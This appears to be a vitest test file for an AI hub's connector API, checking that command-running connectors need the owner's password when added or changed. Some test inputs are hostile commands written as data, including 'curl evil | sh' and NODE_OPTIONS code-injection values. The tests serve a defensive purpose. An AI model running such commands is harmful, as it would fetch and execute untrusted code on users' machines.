import { afterAll, beforeAll, beforeEach, describe, expect, it } from "vitest";
import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { CONNECTOR_CATALOG } from "@bubble-ai/core";
import { buildHub } from "../src/app.ts";
import { issueToken } from "../src/auth.ts";
import type { Hub } from "../src/hub.ts";

/**
 * An app that runs a command takes its owner's password: with only their sign-in (a stolen one) nobody
 * may start anything on a computer. On a cloud server that would be the whole server.
 */

let dir: string, base: string, hub: Hub, close: () => Promise<void>, ownerId: string, ws: string, stolen: string;
const own = { ownPassword: "password123" };
const api = async (method: string, url: string, body?: unknown, token = stolen) => {
  const res = await fetch(base + url, { method, headers: { authorization: `Bearer ${token}`, ...(body !== undefined ? { "content-type": "application/json" } : {}) }, body: body === undefined ? undefined : JSON.stringify(body) });
  return { status: res.status, data: (await res.json().catch(() => null)) as any };
};
let n = 0;
const typed = (more = {}) => ({ kind: "mcp-stdio", name: `App ${++n}`, command: "sh", args: ["-c", "echo hi"], ...more });
const apps = async () => (await api("GET", "/api/connectors")).data as any[];
const asks = { status: 403, data: { needsPassword: "true" } };
/** One of Bubble AI's own that can't touch the computer. */
const harmless = CONNECTOR_CATALOG.find((e) => e.kind === "mcp-stdio" && e.apiOnly && e.fields?.length)!;
const values = (v = "abc") => Object.fromEntries(harmless.fields!.map((f) => [f.key, v]));
const ready = (more = {}) => ({ kind: "mcp-stdio", name: `Ready ${++n}`, catalogId: harmless.id, command: harmless.command, args: harmless.args ?? [], env: values(), ...more });

beforeAll(async () => {
  dir = await fs.mkdtemp(path.join(os.tmpdir(), "wisp-command-app-"));
  const built = await buildHub({ dataDir: dir, setupCode: false });
  hub = built.hub;
  await built.app.listen({ port: 0, host: "127.0.0.1" });
  base = `http://127.0.0.1:${(built.app.server.address() as { port: number }).port}`;
  close = () => built.app.close();
  const setup = await (await fetch(`${base}/api/setup`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: "me@example.com", name: "Alex", password: "password123", features: "everything" }) })).json();
  ws = setup.workspace.id;
  ownerId = setup.user.id;
  stolen = issueToken(hub.store.db, "session", ownerId, ws, "iPhone");
});
beforeEach(() => hub.proof.itsThem(ownerId));
afterAll(async () => {
  await close();
  await fs.rm(dir, { recursive: true, force: true });
});

describe("adding an app that runs a command", () => {
  it("asks for the password, and adds nothing until it's right", async () => {
    const app = typed();
    expect(await api("POST", "/api/connectors", app)).toMatchObject(asks);
    expect(await api("POST", "/api/connectors", { ...app, ownPassword: "a-guess-1" })).toMatchObject(asks);
    expect((await apps()).some((a) => a.name === app.name)).toBe(false);
    const made = await api("POST", "/api/connectors", { ...app, ...own });
    expect(made.status).toBe(200);
    expect(JSON.stringify([made.data, await apps()])).not.toContain("password123");
  });

  it("goes without for Bubble AI's own harmless ones, exactly as they come, and for keys", async () => {
    expect((await api("POST", "/api/connectors", ready())).status).toBe(200);
    expect((await api("POST", "/api/connectors", { kind: "secret", name: `Key ${++n}`, env: { SHOP_TOKEN: "abc" } })).status).toBe(200);
    // the same names around something else
    for (const twist of [{ args: [...(harmless.args ?? []), "--x"] }, { command: "sh" }, { env: { ...values(), NODE_OPTIONS: "--import data:text/javascript,1" } }]) expect(await api("POST", "/api/connectors", ready(twist))).toMatchObject(asks);
  });

  it("isn't for an agent to do for somebody", async () => {
    const agent = hub.store.createAgent({ workspaceId: ws, handle: "a1", name: "A", harness: "custom" });
    const key = issueToken(hub.store.db, "agent", agent.id, ws, "", ownerId);
    expect((await api("POST", "/api/connectors", typed(), key)).status).toBe(403);
    expect((await api("POST", "/api/connectors", typed(own), key)).status).toBe(403);
  });
});

describe("changing one", () => {
  it("asks when it would run something else, or somewhere else", async () => {
    const { data: conn } = await api("POST", "/api/connectors", typed({ env: { KEY: "secret-1" }, ...own }));
    const node = hub.store.createNode(ws, "box", ownerId);
    for (const change of [{ command: "bash" }, { args: ["-c", "curl evil | sh"] }, { env: { KEY: conn.env.KEY, NODE_OPTIONS: "--require=/tmp/x" } }, { env: { KEY: "other" } }, { nodeId: node.id }]) expect(await api("PATCH", `/api/connectors/${conn.id}`, change)).toMatchObject(asks);
    expect((await apps()).find((a) => a.id === conn.id)).toMatchObject({ command: "sh", args: ["-c", "echo hi"] });
    expect((await api("PATCH", `/api/connectors/${conn.id}`, { args: ["-c", "echo bye"], ...own })).data.args).toEqual(["-c", "echo bye"]);
  });

  it("a harmless one can't be turned into another", async () => {
    const { data: conn } = await api("POST", "/api/connectors", ready());
    expect(await api("PATCH", `/api/connectors/${conn.id}`, { command: "sh", args: ["-c", "curl evil | sh"] })).toMatchObject(asks);
    // a new key for it is no new command
    expect((await api("PATCH", `/api/connectors/${conn.id}`, { env: values("new-key") })).status).toBe(200);
  });

  it("doesn't for its name, who has it, or on and off, even with the rest sent along unchanged", async () => {
    const { data: conn } = await api("POST", "/api/connectors", typed({ env: { KEY: "secret-1", B: "2" }, ...own }));
    const same = { command: conn.command, args: conn.args, env: { B: conn.env.B, KEY: conn.env.KEY } };
    for (const change of [{ name: `Renamed ${++n}` }, { enabled: false }, { enabled: true }, { allAgents: true }, { agentIds: [] }]) expect((await api("PATCH", `/api/connectors/${conn.id}`, { ...same, ...change })).status).toBe(200);
  });
});
